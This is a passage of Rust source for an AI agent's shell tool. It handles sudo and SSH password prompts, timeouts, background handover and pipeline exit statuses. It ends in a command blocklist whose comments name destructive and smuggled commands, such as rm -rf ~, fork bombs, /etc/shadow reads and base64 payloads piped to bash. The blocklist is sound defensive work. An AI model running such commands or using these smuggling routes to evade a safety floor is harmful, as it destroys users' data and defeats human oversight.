                // Worth a line: the command looks long to a reader, and the
                // reason it ran inline is not visible anywhere else.
                Detach::Mentioned { marker } => tracing::debug!(
                    target: "background_task",
                    "Running inline: '{marker}' appears only as data (heredoc body or quoted \
                     argument), not as a command"
                ),
                // #1149: a `timeout` cap below the deadline finishes inside the
                // window on its own, so detaching it would spend a turn to save
                // nothing. Worth a line, because "why did this long-looking
                // command run inline" is otherwise invisible.
                Detach::WrappedShort { marker, cap } => tracing::debug!(
                    target: "background_task",
                    "Running inline: '{marker}' is wrapped in a {cap}s timeout, inside the \
                     {effective_timeout}s deadline"
                ),
                Detach::No => {}
            }
        }

        // Detect sudo commands and request password via callback
        let sudo_password = if is_sudo {
            if let Some(ref callback) = context.sudo_callback {
                match callback(input.command.clone()).await {
                    Ok(Some(password)) => Some(password),
                    Ok(None) => return Ok(ToolResult::error("Sudo cancelled by user".to_string())),
                    Err(e) => return Ok(ToolResult::error(format!("Sudo prompt failed: {}", e))),
                }
            } else {
                None // No callback — run normally (will fail if password needed)
            }
        } else {
            None
        };

        // Execute command with timeout — use piped stdin for sudo password
        // RTK rewrite tracking (hoisted from normal-execution branch)
        #[cfg(feature = "rtk")]
        let mut rtk_was_rewritten = false;

        // #910: the side channel the status suffix writes `${PIPESTATUS[@]}`
        // into. Decided here, before any spawn, and cleared first so a file
        // left behind by an earlier process at the same pid cannot be read
        // back as this command's status.
        let pipestatus_file = pipestatus_side_channel_path();
        let _ = std::fs::remove_file(&pipestatus_file);

        let output = if let Some(password) = sudo_password {
            // Rewrite command to read password from stdin via -S flag
            // Use -p "" to suppress sudo's own prompt (we handle it in the TUI)
            let sudo_cmd = if input.command.trim_start().starts_with("sudo -S ") {
                input.command.clone()
            } else {
                input.command.replacen("sudo ", "sudo -S -p \"\" ", 1)
            };

            // Tree-kill anchor: capture the child pid so the timeout arm can
            // taskkill /T the whole tree, not just the shell process (H-02).
            let sudo_child_pid = std::sync::atomic::AtomicU32::new(0);
            let command_future = async {
                use crate::utils::shell::PushShellCommand;
                let mut cmd = Command::new(shell);
                // Reap the child if this future is dropped. A timeout drops it, and
                // tokio leaves the process running unless told otherwise (#1046).
                cmd.kill_on_drop(true);
                // Verbatim command line: .arg()'s MSVC escaping corrupts quoted
                // commands once cmd.exe re-parses them (H-05).
                cmd.push_shell_command(shell_arg, &sudo_cmd)
                    .current_dir(&working_dir)
                    .stdin(std::process::Stdio::piped())
                    .stdout(std::process::Stdio::piped())
                    .stderr(std::process::Stdio::piped());
                apply_context_env(&mut cmd, context);
                detach_session_pre_exec(&mut cmd);
                let mut child = cmd.spawn()?;
                sudo_child_pid.store(
                    child.id().unwrap_or(0),
                    std::sync::atomic::Ordering::Relaxed,
                );

                // Write password to stdin and close it
                if let Some(mut stdin) = child.stdin.take() {
                    if let Err(e) = stdin.write_all(format!("{}\n", password).as_bytes()).await {
                        tracing::warn!(error = %e, "failed to write password to bash stdin");
                    }
                    drop(stdin);
                }

                child.wait_with_output().await
            };

            match timeout(Duration::from_secs(effective_timeout), command_future).await {
                Ok(Ok(output)) => output,
                Ok(Err(e)) => {
                    return Ok(ToolResult::error(format!(
                        "Command execution failed: {}",
                        e
                    )));
                }
                Err(_) => {
                    // kill_on_drop reaped the shell; the grandchildren (the
                    // actual work processes) survive it — sweep the tree (H-02).
                    crate::utils::shell::kill_process_tree(
                        sudo_child_pid.load(std::sync::atomic::Ordering::Relaxed),
                    );
                    return Err(ToolError::Timeout(effective_timeout));
                }
            }
        } else if let Some(ssh_target) = parse_ssh_invocation(&input.command) {
            // SSH-like commands need special handling: pre_exec/setsid means
            // the child has no TTY, so an interactive password prompt would
            // exit immediately with "no controlling terminal". We probe with
            // BatchMode=yes first (key-only auth) and fall back to the
            // password callback + SSH_ASKPASS if the probe rejects auth.
            let probe_cmd = inject_batch_mode(&input.command);
            // Tree-kill anchor for the timeout arm (H-02).
            let probe_child_pid = std::sync::atomic::AtomicU32::new(0);
            let probe_future = async {
                use crate::utils::shell::PushShellCommand;
                let mut cmd = Command::new(shell);
                // Reap the child if this future is dropped. A timeout drops it, and
                // tokio leaves the process running unless told otherwise (#1046).
                cmd.kill_on_drop(true);
                // Verbatim command line (H-05).
                cmd.push_shell_command(shell_arg, &probe_cmd)
                    .current_dir(&working_dir)
                    .stdin(std::process::Stdio::null())
                    .stdout(std::process::Stdio::piped())
                    .stderr(std::process::Stdio::piped());
                apply_context_env(&mut cmd, context);
                detach_session_pre_exec(&mut cmd);
                let child = cmd.spawn()?;
                probe_child_pid.store(
                    child.id().unwrap_or(0),
                    std::sync::atomic::Ordering::Relaxed,
                );
                child.wait_with_output().await
            };

            let probe_output =
                match timeout(Duration::from_secs(effective_timeout), probe_future).await {
                    Ok(Ok(o)) => o,
                    Ok(Err(e)) => {
                        return Ok(ToolResult::error(format!(
                            "Command execution failed: {}",
                            e
                        )));
                    }
                    Err(_) => {
                        // Sweep the orphaned process tree (H-02).
                        crate::utils::shell::kill_process_tree(
                            probe_child_pid.load(std::sync::atomic::Ordering::Relaxed),
                        );
                        return Err(ToolError::Timeout(effective_timeout));
                    }
                };

            let probe_stderr = String::from_utf8_lossy(&probe_output.stderr).to_string();
            let probe_succeeded = probe_output.status.success();
            let auth_failed = !probe_succeeded && ssh_stderr_is_auth_failure(&probe_stderr);

            if probe_succeeded || !auth_failed {
                probe_output
            } else if let Some(ref callback) = context.ssh_callback {
                // Auth failed and a password callback is wired — request the
                // password from the user, then retry with SSH_ASKPASS pointing
                // at a script that emits the password to stdout.
                let prompt = format!(
                    "{} ({})",
                    ssh_target,
                    input.command.split_whitespace().next().unwrap_or("ssh")
                );
                let password = match callback(prompt).await {
                    Ok(Some(p)) => p,
                    Ok(None) => {
                        return Ok(ToolResult::error(
                            "SSH password cancelled by user".to_string(),
                        ));
                    }
                    Err(e) => {
                        return Ok(ToolResult::error(format!(
                            "SSH password prompt failed: {}",
                            e
                        )));
                    }
                };

                let askpass = match SshAskpass::new(&password) {
                    Ok(a) => a,
                    Err(e) => {
                        return Ok(ToolResult::error(format!(
                            "Failed to set up SSH_ASKPASS: {}",
                            e
                        )));
                    }
                };

                // Tree-kill anchor for the timeout arm (H-02).
                let retry_child_pid = std::sync::atomic::AtomicU32::new(0);
                let retry_future = async {
                    use crate::utils::shell::PushShellCommand;
                    let mut cmd = Command::new(shell);
                    // Reap the child if this future is dropped. A timeout drops it, and
                    // tokio leaves the process running unless told otherwise (#1046).
                    cmd.kill_on_drop(true);
                    // Verbatim command line (H-05).
                    cmd.push_shell_command(shell_arg, &input.command)
                        .current_dir(&working_dir)
                        .stdin(std::process::Stdio::null())
                        .stdout(std::process::Stdio::piped())
                        .stderr(std::process::Stdio::piped())
                        .env("SSH_ASKPASS", askpass.script_path())
                        .env("SSH_ASKPASS_REQUIRE", "force")
                        // SSH_ASKPASS_REQUIRE=force on modern OpenSSH ignores
                        // DISPLAY, but older builds (Debian 11, macOS preinstalled)
                        // still gate on it being non-empty. Keep both happy.
                        .env("DISPLAY", ":0");
                    apply_context_env(&mut cmd, context);
                    detach_session_pre_exec(&mut cmd);
                    let child = cmd.spawn()?;
                    retry_child_pid.store(
                        child.id().unwrap_or(0),
                        std::sync::atomic::Ordering::Relaxed,
                    );
                    child.wait_with_output().await
                };

                match timeout(Duration::from_secs(effective_timeout), retry_future).await {
                    Ok(Ok(output)) => output,
                    Ok(Err(e)) => {
                        return Ok(ToolResult::error(format!("SSH retry failed: {}", e)));
                    }
                    Err(_) => {
                        // Sweep the orphaned process tree (H-02).
                        crate::utils::shell::kill_process_tree(
                            retry_child_pid.load(std::sync::atomic::Ordering::Relaxed),
                        );
                        return Err(ToolError::Timeout(effective_timeout));
                    }
                }
            } else {
                // No password callback wired (channel session) — return the
                // probe output as-is so the agent sees the auth-failure
                // stderr and can either retry with explicit `-i <key>` or
                // ask the user out of band.
                probe_output
            }
        } else {
            // Normal execution (no sudo password needed).
            // stdin is set to /dev/null to detach from the parent TTY — when
            // the TUI is running with mouse capture enabled, leaving stdin
            // inherited lets subshells (pipes, `read`, `cat`) swallow
            // mouse-report escape sequences off the terminal and emit them
            // on stdout, where they land in the tool-output buffer and
            // leak into the rendered TUI message.
            // setsid() additionally puts the child in a fresh session
            // with no controlling TTY — programs that bypass stdin and
            // open /dev/tty directly (ssh prompt, sudo getpass) cannot
            // steal the user's keyboard or corrupt the TUI.

            // RTK rewriting: if the rtk feature is enabled and RTK is available,
            // try to rewrite the command to save tokens (60-90% reduction).
            #[cfg(feature = "rtk")]
            let execution_command = if crate::rtk::is_rtk_available().await {
                match crate::rtk::rewrite_command(&input.command).await {
                    Some(result) => {
                        tracing::debug!(
                            "RTK rewrote command: '{}' -> '{}'",
                            input.command,
                            result.rewritten_command
                        );
                        rtk_was_rewritten = result.was_rewritten;
                        result.rewritten_command
                    }
                    None => input.command.clone(),
                }
            } else {
                input.command.clone()
            };

            #[cfg(not(feature = "rtk"))]
            let execution_command = input.command.clone();

            // The trait must be in scope HERE rather than in the async block
            // that used to own the spawn: the child is now built outside it so
            // the grace arm and the kill arm spawn from one Command.
            use crate::utils::shell::PushShellCommand as _;

            // Build the child ONCE, so the grace arm and the kill arm spawn
            // from an identical command: same shell, same env, same setsid.
            let mut cmd = Command::new(shell);
            // Reap the child if this future is dropped. A timeout drops it, and
            // tokio leaves the process running unless told otherwise (#1046).
            // The grace arm does NOT drop it — it moves the child into the
            // continuation — so this reaper only fires on the kill arm.
            cmd.kill_on_drop(true);
            // Verbatim command line (H-05). This is the main execution path:
            // every quoted command the model sends flows through here.
            // #910: `shell_command_text` appends the PIPESTATUS suffix (on a
            // shell that has it) and `PIPESTATUS_ENV` names the side channel it
            // writes to; the command itself is still passed through verbatim.
            cmd.push_shell_command(shell_arg, &shell_command_text(&execution_command))
                .env(PIPESTATUS_ENV, &pipestatus_file)
                .current_dir(&working_dir)
                .stdin(std::process::Stdio::null())
                .stdout(std::process::Stdio::piped())
                .stderr(std::process::Stdio::piped());
            apply_context_env(&mut cmd, context);
            detach_session_pre_exec(&mut cmd);

            // ONE deadline (#752). An inline run that reaches its deadline is
            // HANDED OVER, never killed: the background manager takes the child
            // over, and the turn returns its run id, pgid and both capture
            // paths. Before the merge this happened only when `timeout_secs`
            // was ABSENT — an explicit deadline opted the call out of handover
            // and bought a killed process, the opposite of what a reader would
            // guess from the param's name.
            //
            // Two exclusions survive, each because the alternative is worse:
            // sudo (its password flow needs the inline tty handshake) and pure
            // workers (`allow_nested=false`, #1195 — nothing may outlive their
            // verdict).
            let grace = Duration::from_secs(effective_timeout);
            let handover_manager = context
                .background_manager
                .clone()
                .filter(|_| !is_sudo)
                .filter(|_| nesting_ok);

            if let Some(mgr) = handover_manager {
                let label =
                    crate::brain::agent::service::background_tasks::short_label(&input.command);
                match mgr
                    .run_or_detach(
                        RunRequest {
                            session_id: context.session_id,
                            cwd: working_dir.clone(),
                            label: label.clone(),
                            command: input.command.clone(),
                            wake,
                        },
                        cmd,
                        Some(grace),
                        // This arm armed `kill_on_drop(true)` above: the flag is
                        // recorded on the reservation so the scope wrapper can
                        // re-assert it after rebuilding the command (#776).
                        true,
                    )
                    .await
                {
                    Ok(crate::brain::agent::service::background_tasks::Handover::Inline(
                        output,
                    )) => output,
                    Ok(crate::brain::agent::service::background_tasks::Handover::Detached {
                        id,
                        pid,
                        output_out,
                        output_err,
                    }) => {
                        // `grace` is always Some now: the deadline IS the
                        // handover trigger, not an opt-in (#752).
                        let waited = format!("after {effective_timeout}s");
                        // #935: the notice is built by a pure function so its
                        // wording — including the sentence that states an empty
                        // capture instead of omitting it — is testable without
                        // spawning a process.
                        let mut handed_over = ToolResult::success(handover_notice(
                            &label,
                            &input.command,
                            &waited,
                            &id,
                            pid,
                            &output_out,
                            &output_err,
                        ));
                        // #787: keys this tool call's `tool_executions` row to
                        // the run, so the completion can write the real outcome
                        // back. Same link as the detached-now arm above.
                        // #808: `handover` is the distinct cause — this run
                        // crossed a deadline, it was not classified long.
                        stamp_detach(&mut handed_over, &id, "handover");
                        return Ok(handed_over);
                    }
                    Err(e) => {
                        return Ok(ToolResult::error(format!(
                            "Command could not be started: {e}"
                        )));
                    }
                }
            } else {
                // Reached only for the two exclusions above — sudo, and pure
                // workers (`allow_nested=false`). No handover manager, so the
                // run holds the turn and is killed at its deadline.
                let exec_child_pid = std::sync::atomic::AtomicU32::new(0);
                let command_future = async {
                    let child = cmd.spawn()?;
                    exec_child_pid.store(
                        child.id().unwrap_or(0),
                        std::sync::atomic::Ordering::Relaxed,
                    );
                    child.wait_with_output().await
                };

                match timeout(Duration::from_secs(effective_timeout), command_future).await {
                    Ok(Ok(output)) => output,
                    Ok(Err(e)) => {
                        return Ok(ToolResult::error(format!(
                            "Command execution failed: {}",
                            e
                        )));
                    }
                    Err(_) => {
                        // kill_on_drop reaped cmd.exe; cargo/cmake/clang-style
                        // grandchildren survive it and keep holding file locks
                        // (target/, .cargo cache) — sweep the tree (H-02).
                        crate::utils::shell::kill_process_tree(
                            exec_child_pid.load(std::sync::atomic::Ordering::Relaxed),
                        );
                        return Err(ToolError::Timeout(effective_timeout));
                    }
                }
            }
        };

        // Convert output to strings
        let stdout = String::from_utf8_lossy(&output.stdout).to_string();
        let stderr = String::from_utf8_lossy(&output.stderr).to_string();
        // #910: the shell's own status is the LAST pipeline element's unless the
        // suffix reported the whole list, so the list is authoritative when
        // there is one. Empty — no pipeline, the `sh` fallback, Windows, or a
        // command that `exec`d — leaves the shell's status standing.
        let pipestatus = read_pipestatus(&pipestatus_file);
        let exit_code = effective_exit_status(&pipestatus, output.status.code().unwrap_or(-1));

        // RTK metrics tracking: record that the command was rewritten.
        // We can't measure "original" tokens without running the command twice,
        // so we record the filtered output size. RTK's own `gain` command tracks
        // the actual savings vs what the unfiltered output would have been.
        #[cfg(feature = "rtk")]
        {
            if rtk_was_rewritten {
                let filtered_output = format!("{}\n{}", stdout, stderr);
                let filtered_tokens = filtered_output.split_whitespace().count();

                let savings = crate::rtk::TokenSavings {
                    command: input.command.clone(),
                    rewritten_command: format!("rtk {}", input.command),
                    original_tokens: 0,
                    filtered_tokens,
                    tokens_saved: 0,
                    savings_percent: 0.0,
                    timestamp: chrono::Utc::now(),
                };

                crate::rtk::global_tracker().record_savings(savings).await;

                tracing::info!(
                    "RTK rewrote command ({} filtered tokens): {}",
                    filtered_tokens,
                    input.command
                );
            }
        }

        // Build output message
        let mut result_text = String::new();

        if !stdout.is_empty() {
            result_text.push_str("STDOUT:\n");
            result_text.push_str(&stdout);
        }

        if !stderr.is_empty() {
            if !result_text.is_empty() {
                result_text.push_str("\n\n");
            }
            result_text.push_str("STDERR:\n");
            result_text.push_str(&stderr);
        }

        if result_text.is_empty() {
            result_text = "(no output)".to_string();
        }

        // grep/rg exit 1 with nothing on stderr means "no line matched" — a
        // successful search with zero results, not a command failure (real
        // errors surface as exit 2+ and/or stderr output). Treating that as a
        // failure inflated the bash failure rate with search noise (#663).
        let search_no_match = is_search_no_match(&input.command, exit_code, &stderr);
        let success = exit_code == 0 || search_no_match;

        if search_no_match && result_text == "(no output)" {
            result_text = "(no matches found)".to_string();
        }

        // #914: state the status on EVERY body, success included. A bare
        // `(no output)` could equally mean "ran, printed nothing" or "never
        // ran"; `(no output) · exit=0` cannot, and `· exit=1` on a no-match
        // search says which of the two greps returned.
        let trailer = status_trailer(exit_code, &pipestatus);
        if result_text == "(no output)" || result_text == "(no matches found)" {
            result_text = format!("{result_text} · {trailer}");
        } else {
            result_text.push_str("\n\n");
            result_text.push_str(&trailer);
        }

        // #1149: `timeout` exits 124 when its OWN cap fired, so a 124 on a
        // command that runs `timeout` is almost always the wrapper killing the
        // run — not the command failing. Say which, because otherwise the two
        // are indistinguishable and a wrapper kill reads as a failed command.
        let timeout_kill = exit_code == TIMEOUT_WRAPPER_STATUS
            && crate::utils::long_command::has_timeout_wrapper(&input.command);
        if timeout_kill {
            result_text.push_str(
                "\n\n(`timeout` reached its cap and killed the command: 124 is the wrapper's \
                 status, not the command's own verdict. `timeout -k 5 N` escalates to SIGKILL \
                 for a child that traps SIGTERM.)",
            );
        }

        // Record the outcome so a follow-up call with the exact same
        // command can be short-circuited by Layer 3 instead of re-running.
        let error_snippet = if !success {
            Some(result_text.chars().take(300).collect::<String>())
        } else {
            None
        };
        record_bash_outcome(
            context.session_id,
            input.command.clone(),
            !success,
            error_snippet,
        );

        // The cwd heads EVERY bash body (#703 follow-up). This is the
        // always-current backstop for a fact that no longer lives in the system
        // prompt: whatever a surface forgot to stamp, and whatever a compaction
        // summarised away, the directory the command actually ran in is stated on
        // the next tool call — no round-trip, no cache break. It is the RESOLVED
        // directory, not the session base, so a per-call `working_dir` override
        // is visible too. A HEADER rather than a trailer suffix on purpose: the
        // status line stays the last thing in the body, which is the #914
        // invariant every reader (and test) already relies on.
        result_text = format!(
            "cwd={}\n{result_text}",
            crate::brain::tools::error::collapse_home(&working_dir)
        );

        let result = if success {
            ToolResult::success(result_text)
        } else {
            ToolResult {
                success: false,
                output: result_text,
                error: Some(format!("Command exited with code {}", exit_code)),
                metadata: std::collections::HashMap::new(),
                images: Vec::new(),
            }
        };

        let result = result
            .with_metadata("exit_code".to_string(), exit_code.to_string())
            .with_metadata("working_dir".to_string(), working_dir.display().to_string());
        Ok(if timeout_kill {
            result.with_metadata("timeout_kill".to_string(), "true".to_string())
        } else {
            result
        })
    }
}

// ─── Reporting the exit status of a command (#910, #914) ─────────────────

/// Environment variable carrying the path of the side channel into which the
/// shell writes `${PIPESTATUS[@]}` once the command has finished (#910).
///
/// A side channel rather than a marker on stdout/stderr because both streams
/// are the caller's data: a marker line appended to either would corrupt the
/// output the model reads, and the background runner captures both to files it
/// hands back verbatim. Only the inline path sets it — a detached run reports
/// its status through the shell's own exit code and needs no file.
pub(crate) const PIPESTATUS_ENV: &str = "OPENCRABS_PIPESTATUS_FILE";

/// `128 + SIGPIPE`: the status a producer reports when its consumer stopped
/// reading (`yes | head -1`). Not a failure — see [`PIPESTATUS_SUFFIX`].
const SIGPIPE_STATUS: i32 = 141;

/// The status GNU `timeout(1)` returns when its own cap fired (#1149). With no
/// wrapper in the command it means nothing in particular; with one it is the
/// wrapper saying it killed the run.
const TIMEOUT_WRAPPER_STATUS: i32 = 124;

/// What the harness appends to a command so a failed pipeline ELEMENT is not
/// lost (#910).
///
/// Why not `set -o pipefail`: piping through `head`/`tail`/`grep` is the normal
/// way an agent trims output, and `yes | head -1` or `cmd | head -20`
/// legitimately ends with the producer killed by SIGPIPE. Under `pipefail`
/// that reports 141 and turns a working command into a reported failure. This
/// suffix reads the per-element statuses instead, ignores 141 (a consumer
/// saying "enough"), and exits with the LEFTMOST remaining non-zero element —
/// so `false | tail -1` is a failure and `cat big | head -20` is not. The same
/// per-element list is written to [`PIPESTATUS_ENV`] so the caller can quote it.
///
/// Appended, never prepended, so the command's own text is untouched (the
/// verbatim-quoting contract, H-05). The leading newline keeps a trailing
/// `# comment` from swallowing it. A command that ends with `exit` or `exec`
/// never reaches the suffix; its own status is the status, which is correct.
const PIPESTATUS_SUFFIX: &str = r#"
__oc_ps=("${PIPESTATUS[@]}")
__oc_eff=0
for __oc_e in "${__oc_ps[@]}"; do
  if [ "$__oc_e" -ne 0 ] && [ "$__oc_e" -ne 141 ]; then __oc_eff=$__oc_e; break; fi
done
if [ "${#__oc_ps[@]}" -gt 1 ] && [ -n "${OPENCRABS_PIPESTATUS_FILE:-}" ]; then
  printf '%s ' "${__oc_ps[@]}" > "$OPENCRABS_PIPESTATUS_FILE" 2>/dev/null
fi
exit "$__oc_eff"
"#;

/// The text to hand the shell: `command` verbatim, plus [`PIPESTATUS_SUFFIX`]
/// on a shell that reports `${PIPESTATUS[@]}`. On the `sh` fallback and on
/// Windows the command is passed through untouched, because the suffix cannot
/// work there and a half-supported shell would be worse than none.
pub(crate) fn shell_command_text(command: &str) -> String {
    if crate::utils::shell::shell_reports_pipestatus() {
        format!("{command}{PIPESTATUS_SUFFIX}")
    } else {
        command.to_string()
    }
}

/// The status to report for a finished command (#910).
///
/// `pipestatus` is the shell's per-element list (`[1, 0]` for
/// `false | tail -1`), or empty when the command was not a pipeline / the
/// shell could not report it — in which case the shell's own status stands.
/// The leftmost element that is neither 0 nor SIGPIPE is the answer: a real
/// failure anywhere in the pipeline is visible, while a producer that died
/// because its consumer stopped reading is not.
pub(crate) fn effective_exit_status(pipestatus: &[i32], shell_status: i32) -> i32 {
    if pipestatus.is_empty() {
        return shell_status;
    }
    pipestatus
        .iter()
        .copied()
        .find(|&code| code != 0 && code != SIGPIPE_STATUS)
        .unwrap_or(0)
}

/// Parse the space-separated `${PIPESTATUS[*]}` the suffix wrote. Anything
/// unparseable is dropped rather than defaulted: a corrupt side channel must
/// read as "no information", never as exit 0.
pub(crate) fn parse_pipestatus(raw: &str) -> Vec<i32> {
    raw.split_whitespace()
        .filter_map(|tok| tok.parse::<i32>().ok())
        .collect()
}

/// A per-call path for the side channel. `pid` plus a process-local counter is
/// unique among live processes; the caller removes any stale file at the same
/// path before spawning, so a recycled pid cannot be read as this command's.
fn pipestatus_side_channel_path() -> std::path::PathBuf {
    static SEQ: std::sync::atomic::AtomicU64 = std::sync::atomic::AtomicU64::new(0);
    let seq = SEQ.fetch_add(1, std::sync::atomic::Ordering::Relaxed);
    std::env::temp_dir().join(format!("opencrabs-pipestatus-{}-{seq}", std::process::id()))
}

/// Read and remove the side channel. An absent file means "no pipeline" — the
/// suffix writes only when the command had one — and is never an error.
fn read_pipestatus(path: &std::path::Path) -> Vec<i32> {
    let raw = std::fs::read_to_string(path).unwrap_or_default();
    let _ = std::fs::remove_file(path);
    parse_pipestatus(&raw)
}

/// The status line every result body carries (#914): `exit=<N>` on its own,
/// plus the per-element list when the command was a pipeline (#910).
///
/// Without this, "the command ran and printed nothing" (`(no output)`), "the
/// search matched nothing" (`(no matches found)`) and "the command never ran"
/// all rendered as the same string, and a lane had to spend a round-trip to
/// tell them apart.
pub(crate) fn status_trailer(exit_code: i32, pipestatus: &[i32]) -> String {
    if pipestatus.len() > 1 {
        let elements: Vec<String> = pipestatus.iter().map(i32::to_string).collect();
        format!("exit={exit_code} pipestatus={}", elements.join(" "))
    } else {
        format!("exit={exit_code}")
    }
}

/// Whether a non-zero bash exit is a benign "search found no matches" rather
/// than a real failure. `grep`/`rg` exit 1 (with nothing on stderr) when no
/// line matches; that is a successful search with zero results, not an error
/// (exit 2+ / stderr output is a genuine error). Counting these as failures
/// inflated the bash failure rate with noise (#663).
///
/// On Windows the same contract holds for `findstr`: exit 1 with empty
/// stderr is "no lines matched", and counting it as a tool failure made
/// every no-match findstr a phantom bash failure in the ledger.
pub(crate) fn is_search_no_match(command: &str, exit_code: i32, stderr: &str) -> bool {
    if exit_code != 1 || !stderr.trim().is_empty() {
        return false;
    }
    // Check each pipe / chain segment's leading command token.
    command.split(['|', ';', '&']).any(|segment| {
        let seg = segment.trim();
        let first = seg.split_whitespace().next().unwrap_or("");
        matches!(first, "grep" | "egrep" | "fgrep" | "rg" | "findstr")
            || seg.starts_with("git grep")
    })
}

/// Hard blocklist check for dangerous commands.
///
/// Returns `Some(reason)` if the command matches a blocked pattern,
/// `None` if the command is allowed to proceed (still requires approval).
///
/// This is intentionally conservative — it blocks patterns that are
/// almost never legitimate in an AI agent context and would cause
/// catastrophic, irreversible damage if executed.
/// Normalize an `rm` target token for blocklist comparison: strip surrounding
/// quotes and map the (already-lowercased) `$HOME` / `${HOME}` env vars to `~`,
/// so `"$HOME"`, `$home`, and `~` all compare equal.
fn normalize_rm_target(tok: &str) -> String {
    let t = tok.trim_matches(|c| c == '"' || c == '\'');
    if let Some(rest) = t
        .strip_prefix("${home}")
        .or_else(|| t.strip_prefix("$home"))
    {
        format!("~{rest}")
    } else {
        t.to_string()
    }
}

/// The single command-safety floor for every execution tool (OC-06).
///
/// `bash` documents its hard blocklist as applying even under approval, but the
/// other shell-running surfaces — dynamic shell executors and cron-embedded
/// shell — ran their commands without it, so `rm -rf ~` (and fork bombs,
/// `/etc/shadow` reads, …) through those tools was a complete bypass of the
/// "immovable floor". This runs the hardcoded blocklist and the runtime TOML
/// blocklist, the same pair `bash` itself uses, and is what those other tools
/// now call. Returns the reason a command is refused, or None when it is
/// allowed.
pub(crate) fn assert_command_allowed(command: &str) -> Option<String> {
    if let Some(reason) = check_blocked_command(command) {
        return Some(reason.to_string());
    }
    check_toml_blocklist(command)
}

pub(crate) fn check_blocked_command(command: &str) -> Option<&'static str> {
    check_blocked_inner(command, 0)
}

/// Strip ONE matching pair of surrounding quotes from a string. Used to peel
/// the code argument out of `bash -c '<code>'` / `echo '<code>' | sh` before
/// re-checking it. Leaves inner quotes alone.
fn unquote(s: &str) -> &str {
    let s = s.trim();
    for q in ['\'', '"'] {
        if s.len() >= 2 && s.starts_with(q) && s.ends_with(q) {
            return &s[1..s.len() - 1];
        }
    }
    s
}

/// Decode a base64 token (standard alphabet) into a UTF-8 string, or `None`.
/// Lets the blocklist see through `echo <b64> | base64 -d | bash`.
fn try_base64_decode(tok: &str) -> Option<String> {
    use base64::Engine as _;
    let bytes = base64::engine::general_purpose::STANDARD
        .decode(tok.trim())
        .ok()?;
    String::from_utf8(bytes).ok()
}

/// Shell interpreters. Kept once so the `-c` payload extractor and the
/// script-file extractor below (#1343) cannot drift apart.
const SHELL_INTERPRETERS: [&str; 6] = ["bash", "sh", "zsh", "dash", "ash", "ksh"];

/// One shell WORD of a command line: the exact source text, quotes included,
/// and the byte range it occupies so a caller can see what separates it from
/// its neighbours.
struct ShellWord<'a> {
    /// The word as written — quote marks, backslashes and all.
    text: &'a str,
    /// Byte offset of the word's first character in the command string.
    start: usize,
    /// Byte offset just past the word's last character.
    end: usize,
}

/// Does this (non-literal) character separate shell words?
///
/// The blank, plus the control operators: `;`, `|`, `&`, `(`, `)`, `<`, `>`.
/// Quotes and backslash-escaped characters never do — `shell_scan::scan` marks
/// those `literal`/`quote_mark`, so `bash -c 'echo a; b'` is ONE word, not two.
fn is_shell_word_separator(ch: char) -> bool {
    ch.is_whitespace() || matches!(ch, ';' | '|' | '&' | '(' | ')' | '<' | '>')
}

/// Split `command` into shell WORDS, quote-aware, through the shared scanner.
///
/// Why words and not whitespace tokens (#1348): a word is the unit the shell
/// hands an interpreter as ONE argument. `bash -c 'find /' 2>&1` passes
/// `find /` as the command string and `2>&1` as a redirection of the OUTER
/// shell; `split_whitespace()` cannot tell those apart, so it glued trailing
/// syntax onto the payload and the leading quote left the command word as
/// `'find`, matching no classifier arm. Word boundaries come from
/// `shell_scan::scan` — the one quote state machine this crate has (#722,
/// #790) — rather than a second scanner grown here.
fn shell_words(command: &str) -> Vec<ShellWord<'_>> {
    let scanned = crate::utils::shell_scan::scan(command);
    debug_assert_eq!(scanned.len(), command.chars().count());
    let mut words: Vec<ShellWord<'_>> = Vec::new();
    let mut start: Option<usize> = None;
    // `scan` emits exactly one tag per input character, so zipping the two
    // keeps every character paired with its own classification.
    for ((offset, ch), tag) in command.char_indices().zip(scanned) {
        if !tag.literal && !tag.quote_mark && is_shell_word_separator(ch) {
            if let Some(s) = start.take() {
                words.push(ShellWord {
                    text: &command[s..offset],
                    start: s,
                    end: offset,
                });
            }
        } else if start.is_none() {
            start = Some(offset);
        }
    }
    if let Some(s) = start {
        words.push(ShellWord {
            text: &command[s..],
            start: s,
            end: command.len(),
        });
    }
    words
}

/// The command string `bash -c` is handed: the ONE word after the flag (#1348).
///
/// `-c` takes exactly one argument; everything after it is `$0`, `$1`, … which
/// the shell never executes as code. So the payload stops at the end of that
/// word — trailing syntax (`| head -2`, `2>&1`, `; echo done`) and positional
/// arguments are NOT part of it.
///
/// Two guards on the read:
/// - the word must DIRECTLY follow the flag: the gap between them may hold only
///   whitespace. A word boundary is also a control operator (`;`, `|`, `&`,
///   `(`, `)`, `<`, `>`), and past one of those the flag never received an
///   argument at all — `bash -c; echo x` is an error, not a payload;
/// - an UNTERMINATED quote is left alone rather than repaired: `shell_scan::scan`
///   runs an open quote to the end of the input, so the tail stays inside the
///   word and the conservative pre-#1348 reading is preserved there.
fn c_flag_payload(command: &str, words: &[ShellWord<'_>], flag: usize) -> Option<String> {
    let arg = words.get(flag + 1)?;
    let gap = &command[words[flag].end..arg.start];
    if !gap.chars().all(char::is_whitespace) {
        return None;
    }
    Some(unquote(arg.text).to_string())
}

/// Pull out any command strings that `command` would hand to a shell
/// interpreter, so the blocklist can re-check them. Covers the common ways a
/// catastrophic command gets smuggled past a literal scan:
///
/// - `bash -c '<code>'`, `sh -lc "<code>"`, `zsh -c …`  (the `-c` payload)
/// - `eval '<code>'`                                     (the eval payload)
/// - `echo '<code>' | bash`, `printf … | sh`            (pipe to a shell)
/// - `echo <b64> | base64 -d | bash`                    (base64 then shell)
///
/// Returns the decoded inner command(s); the caller recurses on each.
pub(crate) fn extract_interpreter_payloads(command: &str) -> Vec<String> {
    let basename = |t: &str| -> String {
        t.trim_start_matches("./")
            .rsplit('/')
            .next()
            .unwrap_or(t)
            .to_lowercase()
    };
    let mut out: Vec<String> = Vec::new();
    let tokens: Vec<&str> = command.split_whitespace().collect();
    // The `-c` payload is one shell WORD, so it is read off the quote-aware
    // segmentation rather than off whitespace tokens (#1348).
    let words = shell_words(command);

    // `<shell> … -c <code>` — the `-c` argument is the code, and only it.
    for i in 0..words.len() {
        if !SHELL_INTERPRETERS.contains(&basename(words[i].text).as_str()) {
            continue;
        }
        for j in (i + 1)..words.len() {
            let tk = words[j].text;
            // `-c`, or a short cluster ending in c (`-lc`, `-ic`); NOT `--norc`.
            let is_c =
                tk == "-c" || (tk.starts_with('-') && !tk.starts_with("--") && tk.ends_with('c'));
            if is_c {
                if let Some(payload) = c_flag_payload(command, &words, j) {
